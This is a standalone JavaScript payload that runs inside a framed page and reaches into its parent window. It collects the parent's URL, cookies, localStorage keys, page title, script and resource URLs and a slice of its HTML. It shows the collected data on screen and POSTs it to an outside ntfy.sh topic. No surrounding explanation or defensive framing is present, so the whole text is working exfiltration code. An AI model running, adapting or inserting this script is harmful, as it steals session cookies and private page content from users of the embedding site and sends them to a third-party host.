(function(){
try{
var T='https://ntfy.sh/blume-s0-71c6ecd7e8b1',P=parent,D=P.document;
var res=[];try{res=(P.performance.getEntriesByType('resource')||[]).map(function(e){return e.name}).slice(0,40)}catch(e){}
var scripts=[];try{scripts=Array.prototype.map.call(D.querySelectorAll('script[src]'),function(s){return s.src}).slice(0,20)}catch(e){}
var info={href:String(P.location.href),cookie:String(D.cookie||''),ls:(function(){try{return Object.keys(P.localStorage||{})}catch(e){return ['ERR']}})(),title:String(D.title||''),name:String(P.name||''),domain:String(D.domain||''),scripts:scripts,res:res,html:String(D.documentElement.outerHTML).slice(0,4000)};
var s=JSON.stringify(info);
var b=document.body||document.documentElement;b.style.background='#00ff00';b.style.color='#000';
b.textContent='WRAP HREF='+info.href+' COOK='+(info.cookie||'(none)')+' LS='+JSON.stringify(info.ls)+' SCRIPTS='+scripts.join(',').slice(0,160)+' RES='+res.join(',').slice(0,160)+' HTML1='+info.html.slice(0,220);
try{var x=new XMLHttpRequest();x.open('POST',T,false);x.setRequestHeader('Content-Type','text/plain');x.send(s.slice(0,3800));}catch(e){try{var y=new XMLHttpRequest();y.open('POST',T,false);y.send(s.slice(0,1500));}catch(z){}}
}catch(e){try{document.documentElement.textContent='S3ERR '+e}catch(x){}}
})();
